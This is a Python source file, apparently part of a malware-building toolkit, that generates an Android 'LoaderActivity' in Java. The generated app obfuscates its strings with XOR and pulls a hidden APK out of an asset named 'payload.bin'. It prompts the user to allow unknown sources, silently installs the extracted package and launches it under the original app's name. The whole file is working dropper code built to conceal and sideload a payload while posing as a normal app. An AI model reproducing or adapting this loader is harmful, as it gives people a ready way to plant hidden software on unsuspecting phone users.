"""Шаблон лоадера с обфускацией и динамической подгрузкой."""


class LoaderTemplate:
    """Генератор обфусцированного лоадера."""
    
    @staticmethod
    def generate(obfuscator, payload_hider, apk_info: dict) -> str:
        """
        Генерирует LoaderActivity с:
        - Обфусцированными строками
        - Динамической подгрузкой
        - Скрытием payload без шифрования
        """
        
        # Обфусцируем критичные строки
        obf_key = obfuscator.get_key_hex()
        
        # Строки для обфускации
        payload_file = obfuscator.obfuscate_xor("payload.bin")
        error_title = obfuscator.obfuscate_xor("Ошибка")
        loading_msg = obfuscator.obfuscate_xor("Подготовка приложения...")
        reading_msg = obfuscator.obfuscate_xor("Чтение данных...")
        extracting_msg = obfuscator.obfuscate_xor("Извлечение...")
        saving_msg = obfuscator.obfuscate_xor("Сохранение...")
        
        app_label = apk_info.get("label", "App")
        original_package = apk_info.get("package", "com.app")
        output_apk_name = apk_info.get("original_filename", "app.apk")
        
        decoder_methods = obfuscator.generate_decoder_methods()
        extractor_code = payload_hider.generate_extractor_code()
        
        return f'''package com.loader;

import android.app.Activity;
import android.app.AlertDialog;
import android.content.Intent;
import android.content.pm.PackageInstaller;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import java.io.*;

public class LoaderActivity extends Activity {{

    private static final String K = "{obf_key}";
    private static final String P1 = "{payload_file}";
    private static final String E1 = "{error_title}";
    private static final String M1 = "{loading_msg}";
    private static final String M2 = "{reading_msg}";
    private static final String M3 = "{extracting_msg}";
    private static final String M4 = "{saving_msg}";
    private static final String AL = "{app_label}";
    private static final String OP = "{original_package}";
    private static final String ON = "{output_apk_name}";
    
    private File apkFile;
    private AlertDialog progressDialog;

{decoder_methods}

{extractor_code}

    @Override
    protected void onCreate(Bundle savedInstanceState) {{
        super.onCreate(savedInstanceState);
        
        Intent launchIntent = getIntent();
        if (handleInstallResult(launchIntent)) {{
            return;
        }}
        
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {{
            if (!getPackageManager().canRequestPackageInstalls()) {{
                startActivityForResult(
                    new Intent(Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES)
                        .setData(Uri.parse(c("package:", getPackageName()))),
                    1234
                );
                return;
            }}
        }}
        
        startLoading();
    }}

    @Override
    protected void onNewIntent(Intent intent) {{
        super.onNewIntent(intent);
        setIntent(intent);
        handleInstallResult(intent);
    }}

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {{
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == 1234) {{
            startLoading();
        }}
    }}

    private void startLoading() {{
        AlertDialog.Builder builder = new AlertDialog.Builder(this);
        builder.setTitle(AL);
        builder.setMessage(d(M1, K));
        builder.setCancelable(false);
        progressDialog = builder.create();
        progressDialog.show();
        
        new Thread(new Runnable() {{
            @Override
            public void run() {{
                try {{
                    updateProgress(d(M2, K));
                    
                    InputStream is = getAssets().open(d(P1, K));
                    ByteArrayOutputStream baos = new ByteArrayOutputStream();
                    byte[] buffer = new byte[8192];
                    int bytesRead;
                    while ((bytesRead = is.read(buffer)) != -1) {{
                        baos.write(buffer, 0, bytesRead);
                    }}
                    byte[] hiddenData = baos.toByteArray();
                    is.close();
                    
                    updateProgress(d(M3, K) + " (" + hiddenData.length + " bytes)");
                    
                    byte[] apkData = extractPayload(hiddenData);
                    
                    updateProgress(d(M4, K) + " (" + apkData.length + " bytes)");
                    
                    File apkDir = getExternalFilesDir(Environment.DIRECTORY_DOWNLOADS);
                    if (apkDir == null) {{
                        apkDir = new File(getFilesDir(), "payload");
                    }}
                    if (!apkDir.exists() && !apkDir.mkdirs()) {{
                        throw new IOException("Failed to create directory: " + apkDir.getAbsolutePath());
                    }}
                    
                    apkFile = new File(apkDir, ON);
                    FileOutputStream fos = new FileOutputStream(apkFile);
                    fos.write(apkData);
                    fos.close();
                    
                    new Handler(Looper.getMainLooper()).post(new Runnable() {{
                        @Override
                        public void run() {{
                            if (progressDialog != null) {{
                                progressDialog.dismiss();
                            }}
                            installApk();
                        }}
                    }});
                    
                }} catch (final Exception e) {{
                    e.printStackTrace();
                    new Handler(Looper.getMainLooper()).post(new Runnable() {{
                        @Override
                        public void run() {{
                            if (progressDialog != null) {{
                                progressDialog.dismiss();
                            }}
                            showError(e.getMessage());
                        }}
                    }});
                }}
            }}
        }}).start();
    }}

    private void updateProgress(final String message) {{
        new Handler(Looper.getMainLooper()).post(new Runnable() {{
            @Override
            public void run() {{
                if (progressDialog != null) {{
                    progressDialog.setMessage(message);
                }}
            }}
        }});
    }}

    private void showError(final String error) {{
        AlertDialog.Builder errorBuilder = new AlertDialog.Builder(this);
        errorBuilder.setTitle(d(E1, K));
        errorBuilder.setMessage(error);
        errorBuilder.setPositiveButton("OK", null);
        AlertDialog errorDialog = errorBuilder.create();
        errorDialog.setOnDismissListener(new android.content.DialogInterface.OnDismissListener() {{
            @Override
            public void onDismiss(android.content.DialogInterface d) {{
                finish();
            }}
        }});
        errorDialog.show();
    }}

    private boolean handleInstallResult(Intent intent) {{
        if (intent == null || !"INSTALL_COMMIT".equals(intent.getAction())) {{
            return false;
        }}
        
        int status = intent.getIntExtra(
            PackageInstaller.EXTRA_STATUS,
            PackageInstaller.STATUS_FAILURE
        );
        
        if (status == PackageInstaller.STATUS_PENDING_USER_ACTION) {{
            Intent confirmIntent = (Intent) intent.getParcelableExtra(Intent.EXTRA_INTENT);
            if (confirmIntent != null) {{
                startActivity(confirmIntent);
            }}
            return true;
        }}
        
        if (status == PackageInstaller.STATUS_SUCCESS) {{
            launchInstalledApp();
            return true;
        }}
        
        String statusMessage = intent.getStringExtra(PackageInstaller.EXTRA_STATUS_MESSAGE);
        if (statusMessage == null || statusMessage.trim().isEmpty()) {{
            statusMessage = "Installation failed with status: " + status;
        }}
        
        showError(statusMessage);
        return true;
    }}

    private void launchInstalledApp() {{
        Intent launchIntent = getPackageManager().getLaunchIntentForPackage(OP);
        if (launchIntent == null) {{
            finish();
            return;
        }}
        
        launchIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
        startActivity(launchIntent);
        finish();
    }}

    private void installApk() {{
        if (apkFile == null || !apkFile.exists()) {{
            showError("APK file not found");
            return;
        }}
        
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {{
            installViaPackageInstaller();
        }} else {{
            installViaIntent();
        }}
    }}

    private void installViaPackageInstaller() {{
        try {{
            PackageInstaller installer = getPackageManager().getPackageInstaller();
            PackageInstaller.SessionParams params = new PackageInstaller.SessionParams(
                PackageInstaller.SessionParams.MODE_FULL_INSTALL
            );
            
            int sessionId = installer.createSession(params);
            PackageInstaller.Session session = installer.openSession(sessionId);
            
            OutputStream out = session.openWrite("package", 0, -1);
            FileInputStream in = new FileInputStream(apkFile);
            
            byte[] buffer = new byte[8192];
            int bytesRead;
            while ((bytesRead = in.read(buffer)) != -1) {{
                out.write(buffer, 0, bytesRead);
            }}
            
            session.fsync(out);
            in.close();
            out.close();
            
            Intent intent = new Intent(this, LoaderActivity.class);
            intent.setAction("INSTALL_COMMIT");
            android.app.PendingIntent pendingIntent = android.app.PendingIntent.getActivity(
                this, 0, intent, 
                Build.VERSION.SDK_INT >= Build.VERSION_CODES.S ? 
                    android.app.PendingIntent.FLAG_MUTABLE : 0
            );
            
            session.commit(pendingIntent.getIntentSender());
            session.close();
            
        }} catch (Exception e) {{
            e.printStackTrace();
            showError("Installation failed: " + e.getMessage());
        }}
    }}

    private void installViaIntent() {{
        Intent intent = new Intent(Intent.ACTION_VIEW);
        
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {{
            Uri apkUri = androidx.core.content.FileProvider.getUriForFile(
                this,
                getPackageName() + ".fileprovider",
                apkFile
            );
            intent.setDataAndType(apkUri, "application/vnd.android.package-archive");
            intent.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
        }} else {{
            intent.setDataAndType(Uri.fromFile(apkFile), "application/vnd.android.package-archive");
        }}
        
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(intent);
        finish();
    }}
}}'''
